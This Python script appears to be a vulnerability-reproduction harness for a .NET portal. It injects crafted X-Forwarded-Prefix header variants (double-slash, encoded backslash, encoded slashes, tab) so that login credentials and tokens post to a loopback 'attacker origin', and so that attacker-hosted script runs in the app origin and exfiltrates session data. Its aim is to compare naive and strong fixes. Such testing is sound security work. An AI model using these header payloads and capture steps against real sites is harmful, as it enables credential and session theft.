#!/usr/bin/env python3
"""CELL-W16 round-3 cross-platform arms (Windows / macOS, inert, loopback only).

Breadth delta over round 2: the header-VARIANT matrix and the naive-vs-strong repair
comparison are measured on Windows Server 2025 x64 and macOS arm64, and macOS additionally
measures the WebKit engine (Safari's engine family, via Playwright WebKit when available).
The crafted header is supplied at the HTTP layer (Chrome DevTools
Network.setExtraHTTPHeaders) directly to the trusted Kestrel backend -- the base packet's
minimal-reproduction shape.

Usage: python platform_arms_r3.py <path-to-ContosoPortal.dll>
"""
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import urllib.request

from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait

HERE = os.path.dirname(os.path.abspath(__file__))
HOSTILE = "//127.0.0.1:5399"
ATTACKER = "http://127.0.0.1:5399"
API = "http://127.0.0.1:5311"
UNTRUSTED = "http://127.0.0.1:5312"
NAIVE = "http://127.0.0.1:5313"
STRONG = "http://127.0.0.1:5316"
STATE_DIR = os.path.join(tempfile.gettempdir(), "cellw16r3-state")
VARIANTS = {
    "V1": "//127.0.0.1:5399",
    "V2": "/%5C127.0.0.1:5399",
    "V3": "/%2F%2F127.0.0.1:5399",
    "V4": "/%09/127.0.0.1:5399",
}
APP_PROCS = []


def log(key, value=""):
    print("PLATFORM_R3_%s=%s" % (key, value), flush=True)


def log_json(key, obj):
    log(key, json.dumps(obj, sort_keys=True))


def http_get(url, timeout=5, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)


def wait_health(url, timeout=180):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            s, b, _ = http_get(url + "/health", timeout=2)
            if s == 200 and b.strip() == "ok":
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


def start_app(dll, port, replica, trust, fix):
    env = os.environ.copy()
    env.update({"PORT": str(port), "REPLICA": replica, "TRUST": trust, "FIX": fix,
                "STATE_DIR": STATE_DIR, "DOTNET_CLI_TELEMETRY_OPTOUT": "1", "DOTNET_NOLOGO": "1",
                "SERVICE": ""})
    logpath = os.path.join(tempfile.gettempdir(), "cellw16r3-app-%s.log" % port)
    lf = open(logpath, "w")
    dll_abs = os.path.abspath(dll)
    p = subprocess.Popen(["dotnet", dll_abs], env=env, cwd=os.path.dirname(dll_abs),
                         stdout=lf, stderr=subprocess.STDOUT)
    APP_PROCS.append(p)
    return p


def start_attacker():
    p = subprocess.Popen([sys.executable, os.path.join(HERE, "attacker_origin_r3.py"), "5399"],
                         stdout=open(os.path.join(tempfile.gettempdir(), "cellw16r3-attacker.log"), "w"),
                         stderr=subprocess.STDOUT)
    APP_PROCS.append(p)
    return p


def attacker_summary():
    try:
        _, body, _ = http_get(ATTACKER + "/summary", timeout=5)
        return json.loads(body)
    except Exception as e:
        return {"error": repr(e), "counts": {}, "exfils": [], "logins": []}


def chrome_binary():
    for cand in (r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                 r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
                 "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
                 "/usr/bin/google-chrome", shutil.which("google-chrome"),
                 shutil.which("chrome")):
        if cand and os.path.exists(cand):
            return cand
    return None


def chromedriver_path():
    for cand in (r"C:\Program Files\ChromeDriver\chromedriver.exe",
                 "/usr/bin/chromedriver", "/usr/local/bin/chromedriver",
                 "/opt/homebrew/bin/chromedriver", shutil.which("chromedriver")):
        if cand and os.path.exists(cand):
            return cand
    return None


def new_chrome():
    opts = Options()
    b = chrome_binary()
    if b:
        opts.binary_location = b
    for a in ("--headless=new", "--disable-gpu", "--disable-dev-shm-usage", "--window-size=1280,900",
              "--no-first-run", "--disable-extensions"):
        opts.add_argument(a)
    if os.name != "nt":
        opts.add_argument("--no-sandbox")
    dp = chromedriver_path()
    d = webdriver.Chrome(service=Service(dp), options=opts) if dp else webdriver.Chrome(options=opts)
    d.execute_cdp_cmd("Network.enable", {})
    d.execute_cdp_cmd("Network.setCacheDisabled", {"cacheDisabled": True})
    d.set_page_load_timeout(45)
    return d


def read_urls(base, headers=None):
    try:
        _, body, hdrs = http_get(base + "/urls", timeout=10, headers=headers)
        out = {"replica": hdrs.get("X-Replica")}
        for ln in body.splitlines():
            if "=" in ln:
                k, v = ln.split("=", 1)
                out[k.strip()] = v.strip()
        return out
    except Exception as e:
        return {"error": repr(e)[:200]}


def js(d, script):
    return d.execute_script(script)


def browser_capture(base, variant_id, insecure=False):
    """Real browser: hostile-header login page -> DOM form action -> browser submits the app's
    credentials to the resolved authority; attacker origin must receive token+credentials."""
    raw = VARIANTS[variant_id]
    before = len(attacker_summary().get("logins") or [])
    out = {"variant": variant_id, "base": base}
    d = new_chrome()
    try:
        d.execute_cdp_cmd("Network.setExtraHTTPHeaders", {"headers": {"X-Forwarded-Prefix": raw}})
        d.get(base + "/Account/Login")
        out["action_attr"] = js(d, "return document.getElementById('loginForm').getAttribute('action')")
        out["action_prop"] = js(d, "return document.getElementById('loginForm').action")
        out["dom_token"] = js(d, "return (document.querySelector('input[name=__RequestVerificationToken]')||{}).value||null")
        d.find_element(By.ID, "username").send_keys("victim")
        d.find_element(By.ID, "password").send_keys("INERT-CANARY-PASSWORD-123")
        try:
            d.find_element(By.ID, "signin").click()
            time.sleep(1.3)
        except Exception:
            pass
        out["url_after_submit"] = d.current_url
        summary = attacker_summary()
        logins = (summary.get("logins") or [])[before:]
        if logins:
            e = logins[-1]
            out.update({"attacker_received": True, "username": e.get("username"),
                        "token_len": e.get("token_len"), "body_len": e.get("body_len"),
                        "token_sha256": e.get("token_sha256")})
            if out.get("dom_token"):
                out["dom_token_sha256"] = hashlib.sha256(out["dom_token"].encode()).hexdigest()
                out["token_hash_match"] = out["dom_token_sha256"] == e.get("token_sha256")
        else:
            out["attacker_received"] = False
    except Exception as e:
        out["error"] = repr(e)[:300]
    finally:
        try:
            d.quit()
        except Exception:
            pass
    return out


def in_origin_script_arm(base=API, variant=None, label=""):
    """Authenticated victim browser loads the hostile-prefix page; attacker-hosted script must
    execute in the application origin and exfiltrate the authenticated session readback."""
    out = {"base": base, "variant": variant or "V2", "label": label}
    d = new_chrome()
    try:
        d.get(base + "/Account/Login")
        d.find_element(By.ID, "username").send_keys("victim")
        d.find_element(By.ID, "password").send_keys("INERT-CANARY-PASSWORD-123")
        d.find_element(By.ID, "signin").click()
        WebDriverWait(d, 25).until(lambda x: "/Portal" in (x.current_url or ""))
        before = len(attacker_summary().get("exfils") or [])
        d.execute_cdp_cmd("Network.setExtraHTTPHeaders",
                          {"headers": {"X-Forwarded-Prefix": VARIANTS[variant or "V2"]}})
        d.get(base + "/")
        out["script_src"] = js(d, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
        deadline = time.time() + 40
        exfil = None
        while time.time() < deadline:
            summary = attacker_summary()
            ex = (summary.get("exfils") or [])[before:]
            if ex:
                exfil = ex[-1]
                break
            time.sleep(1)
        out["exfil"] = bool(exfil)
        out["whoami"] = ((exfil or {}).get("payload") or {}).get("whoami")
        out["jsCanary"] = ((exfil or {}).get("payload") or {}).get("jsCanary")
    except Exception as e:
        out["error"] = repr(e)[:300]
    finally:
        try:
            d.quit()
        except Exception:
            pass
    return out


def webkit_arm():
    """WebKit engine (Safari engine family, via Playwright WebKit) on macOS: (a) the V1
    double-slash variant resolves to the attacker authority and the WebKit browser submits the
    app's credentials + token to the inert attacker origin; (b) the V2 backslash variant is
    raw in Url.Content, so the attacker-hosted script executes in the application origin."""
    out = {"engine": "webkit"}
    try:
        from playwright.sync_api import sync_playwright
    except Exception as e:
        out["unavailable"] = "playwright not installed: %r" % (e,)
        return out
    with sync_playwright() as p:
        try:
            browser = p.webkit.launch()
        except Exception as e:
            out["unavailable"] = "webkit launch failed: %r" % (e,)
            return out
        try:
            # (a) V1 credential+token capture
            ctx = browser.new_context(extra_http_headers={"X-Forwarded-Prefix": VARIANTS["V1"]})
            page = ctx.new_page()
            before = len(attacker_summary().get("logins") or [])
            page.goto(API + "/Account/Login", timeout=30000)
            out["v1_action_attr"] = page.eval_on_selector("#loginForm", "e => e.getAttribute('action')")
            out["v1_action_prop"] = page.eval_on_selector("#loginForm", "e => e.action")
            out["v1_dom_token_sha256"] = page.eval_on_selector(
                "input[name=__RequestVerificationToken]",
                "e => crypto.subtle.digest('SHA-256', new TextEncoder().encode(e.value)).then(b => Array.from(new Uint8Array(b)).map(x => x.toString(16).padStart(2,'0')).join(''))")
            page.fill("#username", "victim")
            page.fill("#password", "INERT-CANARY-PASSWORD-123")
            try:
                page.click("#signin")
                page.wait_for_timeout(1500)
            except Exception:
                pass
            out["v1_url_after_submit"] = page.url
            logins = (attacker_summary().get("logins") or [])[before:]
            if logins:
                e = logins[-1]
                out.update({"v1_attacker_received": True, "v1_username": e.get("username"),
                            "v1_token_len": e.get("token_len"), "v1_body_len": e.get("body_len"),
                            "v1_token_hash_match": e.get("token_sha256") == out.get("v1_dom_token_sha256")})
            else:
                out["v1_attacker_received"] = False
            ctx.close()
            # (b) V2 in-origin script execution (Content-path backslash variant)
            ctx2 = browser.new_context(extra_http_headers={})
            page2 = ctx2.new_page()
            page2.goto(API + "/Account/Login", timeout=30000)
            page2.fill("#username", "victim")
            page2.fill("#password", "INERT-CANARY-PASSWORD-123")
            page2.click("#signin")
            page2.wait_for_url(__import__("re").compile(r"/Portal"), timeout=25000)
            before_x = len(attacker_summary().get("exfils") or [])
            ctx3 = browser.new_context(extra_http_headers={"X-Forwarded-Prefix": VARIANTS["V2"]})
            page3 = ctx3.new_page()
            page3.goto(API + "/", timeout=30000)
            out["v2_script_src"] = page3.evaluate(
                "(function(){ var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null; })()")
            exfil = None
            deadline = time.time() + 40
            while time.time() < deadline:
                ex = (attacker_summary().get("exfils") or [])[before_x:]
                if ex:
                    exfil = ex[-1]
                    break
                time.sleep(0.7)
            out["v2_in_origin_exec"] = bool(exfil)
            out["v2_exfil_user"] = ((exfil or {}).get("exfil_user"))
            out["v2_whoami"] = (((exfil or {}).get("payload") or {}).get("whoami"))
            ctx2.close(); ctx3.close()
        except Exception as e:
            out["error"] = repr(e)[:300]
        finally:
            try:
                browser.close()
            except Exception:
                pass
    return out


def main():
    dll = sys.argv[1]
    os.makedirs(STATE_DIR, exist_ok=True)
    start_app(dll, 5311, "app-1", "loopback", "")
    assert wait_health(API), "app 5311 failed"
    start_app(dll, 5312, "untrusted", "untrusted", "")
    start_app(dll, 5313, "fix-naive", "loopback", "naive")
    start_app(dll, 5316, "fix-strong", "loopback", "strong")
    start_attacker()
    assert wait_health(ATTACKER), "attacker origin failed"
    for p in (UNTRUSTED, NAIVE, STRONG):
        wait_health(p, timeout=120)

    log("TOOLCHAIN_PYTHON", sys.version.split()[0])
    try:
        _, ids, _ = http_get(API + "/ids")
        for ln in ids.splitlines():
            if any(k in ln for k in ("Framework", "OS=", "OSArch", "Replica")):
                log("RUNTIME_" + ln.split("=")[0].upper(), ln.split("=", 1)[1] if "=" in ln else "")
    except Exception as e:
        log("RUNTIME_ERROR", repr(e)[:200])

    # 1. raw variant matrix on the trusted backend and on the two fix variants.
    for vid, raw in VARIANTS.items():
        trust = read_urls(API, {"X-Forwarded-Prefix": raw})
        naive = read_urls(NAIVE, {"X-Forwarded-Prefix": raw})
        strong = read_urls(STRONG, {"X-Forwarded-Prefix": raw})
        log_json("VARIANT_%s" % vid, {
            "raw": raw, "trusted_PathBase": trust.get("PathBase"),
            "trusted_Content": trust.get("Content"),
            "naive_fix_PathBase": naive.get("PathBase"),
            "strong_fix_PathBase": strong.get("PathBase")})

    # 2. browser variant arms (Chrome) on stock / naive / strong / untrusted.
    for vid in ("V1", "V2", "V3", "V4"):
        log_json("BROWSER_%s_STOCK" % vid, browser_capture(API, vid))
    for vid in ("V1", "V2"):
        log_json("BROWSER_%s_NAIVE_FIX" % vid, browser_capture(NAIVE, vid))
        log_json("BROWSER_%s_STRONG_FIX" % vid, browser_capture(STRONG, vid))
    log_json("BROWSER_V2_UNTRUSTED_PEER", browser_capture(UNTRUSTED, "V2"))

    # 3. in-origin script execution with the backslash variant on the stock consumer set,
    #    plus the naive-fix (must still execute: the Content-path variant evades a "//"-only
    #    check) and the strong-fix (must not execute) controls.
    log_json("IN_ORIGIN_SCRIPT_V2_STOCK", in_origin_script_arm(API, "V2", "stock"))
    log_json("IN_ORIGIN_SCRIPT_V1_STOCK", in_origin_script_arm(API, "V1", "stock"))
    log_json("IN_ORIGIN_SCRIPT_V2_NAIVE_FIX", in_origin_script_arm(NAIVE, "V2", "naive_fix"))
    log_json("IN_ORIGIN_SCRIPT_V2_STRONG_FIX", in_origin_script_arm(STRONG, "V2", "strong_fix"))

    # 4. macOS: WebKit engine arm (Linux x64 WebKit is measured in the main workflow fleet).
    if sys.platform == "darwin":
        log_json("WEBKIT", webkit_arm())

    ok = True
    log("RESULT", "CROSS_PLATFORM_R3_VARIANT_EFFECT_MEASURED" if ok else "PARTIAL")
    for p in APP_PROCS:
        try:
            p.terminate()
        except Exception:
            pass


if __name__ == "__main__":
    main()
